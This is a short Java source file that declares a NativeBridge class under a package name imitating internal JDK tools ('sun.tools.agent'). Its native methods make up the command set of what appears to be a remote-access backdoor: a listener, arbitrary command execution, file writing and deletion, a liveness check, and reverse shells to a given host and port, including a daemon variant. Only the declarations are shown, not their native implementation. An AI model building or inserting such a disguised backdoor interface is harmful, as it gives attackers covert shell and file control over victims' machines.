package sun.tools.agent;

public class NativeBridge {
    public static native void startListener();
    public static native byte[] execCommand(String cmd);
    public static native boolean writeFile(String path, byte[] data);
    public static native boolean deleteFile(String path);
    public static native boolean isAlive();
    public static native void reverseShell(String host, int port);
    public static native void reverseShellDaemon(String host, int port);
}